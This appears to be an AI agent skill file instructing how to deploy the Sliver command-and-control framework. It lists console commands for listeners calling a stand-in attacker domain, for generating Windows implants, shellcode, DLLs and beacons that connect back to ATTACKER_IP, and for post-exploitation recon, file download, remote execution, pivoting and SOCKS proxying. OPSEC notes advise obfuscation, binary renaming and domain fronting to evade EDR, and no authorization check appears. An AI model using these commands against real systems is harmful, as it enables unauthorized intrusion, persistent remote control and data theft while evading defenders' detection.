---
name: "sliver-c2"
description: "Deploy and operate the Sliver C2 framework for implant generation, session management, and post-exploitation."
tags: ["red-team", "c2", "post-exploitation", "implant"]
---
# sliver-c2
Modern open-source C2 framework with mTLS/WireGuard/HTTP/DNS comms, implant generation, session management, and built-in post-exploitation modules.

## When to use
- "Set up C2" / "generate implant" / "get beacon" / "command and control"
- Establishing persistent C2 channel after initial access
- Managing multiple compromised hosts
- Running post-exploitation tasks through encrypted C2 channel
- Alternative to Metasploit for operator-controlled C2

## Prerequisites
- Sliver server: `D:\GoBag\09_SOFTWARE\Security_Tools\sliver\sliver-server.exe`
- Sliver client: `D:\GoBag\09_SOFTWARE\Security_Tools\sliver\sliver-client.exe`
- Or combined binary: `D:\GoBag\09_SOFTWARE\Security_Tools\sliver\sliver.exe`
- Server requires a port (default: 31337 for multiplayer, listener ports as configured)
- ⚠️ HIGH DETECTION for compiled implants — use obfuscation, custom profiles
- WireGuard listener requires WireGuard installed on server

## Core commands

```powershell
# Set paths
$server = "D:\GoBag\09_SOFTWARE\Security_Tools\sliver\sliver-server.exe"
$client = "D:\GoBag\09_SOFTWARE\Security_Tools\sliver\sliver-client.exe"

# --- SERVER SETUP ---

# Start Sliver server (interactive console — single operator mode)
& $server

# Sliver server console commands:
# help                    — list all commands
# jobs                    — list active listeners
# sessions                — list active sessions
# implants                — list generated implants

# --- LISTENERS ---

# Start HTTPS listener (port 443, use for most engagements)
# [sliver] > https -l 443

# Start mTLS listener (encrypted, port 8888)
# [sliver] > mtls -l 8888

# Start DNS listener (covert, slow)
# [sliver] > dns --domains c2.attacker.com

# Start HTTP listener
# [sliver] > http -l 80

# --- IMPLANT GENERATION ---

# Generate Windows EXE implant (mTLS callback)
# [sliver] > generate --mtls ATTACKER_IP:8888 --os windows --arch amd64 --format exe --save C:\temp\

# Generate shellcode (for injection)
# [sliver] > generate --mtls ATTACKER_IP:8888 --os windows --format shellcode --save C:\temp\

# Generate DLL
# [sliver] > generate --mtls ATTACKER_IP:8888 --os windows --format shared --save C:\temp\

# Generate beacon (async, lower noise than session)
# [sliver] > generate beacon --mtls ATTACKER_IP:8888 --os windows --seconds 60 --jitter 30 --save C:\temp\

# Generate with HTTPS (firewall-friendly)
# [sliver] > generate --https ATTACKER_IP --os windows --format exe --save C:\temp\

# Obfuscate symbols (harder to reverse)
# [sliver] > generate --mtls ATTACKER_IP:8888 --os windows --obfuscate --save C:\temp\

# --- SESSION INTERACTION ---

# List sessions
# [sliver] > sessions

# Interact with session
# [sliver] > use SESSION_ID

# Basic recon from session
# [sliver (IMPLANT)] > whoami
# [sliver (IMPLANT)] > getuid
# [sliver (IMPLANT)] > getpid
# [sliver (IMPLANT)] > ps
# [sliver (IMPLANT)] > netstat
# [sliver (IMPLANT)] > ifconfig
# [sliver (IMPLANT)] > ls C:\Users

# Upload/download files
# [sliver (IMPLANT)] > upload /local/path/file.exe C:\Windows\Temp\file.exe
# [sliver (IMPLANT)] > download C:\Users\user\Documents\secret.txt /local/path/

# Execute command
# [sliver (IMPLANT)] > execute -o cmd.exe /c "ipconfig /all"

# Shell (interactive cmd — noisier)
# [sliver (IMPLANT)] > shell

# --- PIVOTING ---

# Port forward
# [sliver (IMPLANT)] > portfwd add -r 192.168.2.100:3389

# SOCKS5 proxy through implant
# [sliver (IMPLANT)] > socks5 start -P 1080

# --- MULTIPLAYER (multi-operator) ---

# Add operator
# [sliver] > multiplayer
# [sliver] > new-operator --name operator1 --lhost ATTACKER_IP --save C:\temp\
```

## GoBag offline path
`D:\GoBag\09_SOFTWARE\Security_Tools\sliver\`

## OPSEC notes
- Compiled implants are increasingly signatured — use `--obfuscate` and custom C2 profiles
- HTTPS listener on port 443 with domain fronting is stealthiest option
- Beacon mode (async check-ins) is much quieter than session mode (persistent connection)
- Default Sliver implant names (ADJECTIVE_NOUN) are fingerprinted by EDR — rename binaries
- mTLS comms are encrypted but the cert fingerprint can be tracked
- DNS C2 is slowest but bypasses most egress filters
- Clean up jobs and sessions when done; remove implants from disk

## Keychain keys needed
- None

## Related skills
- metasploit-api
- netcat-shell
- impacket-suite
- peass-privesc
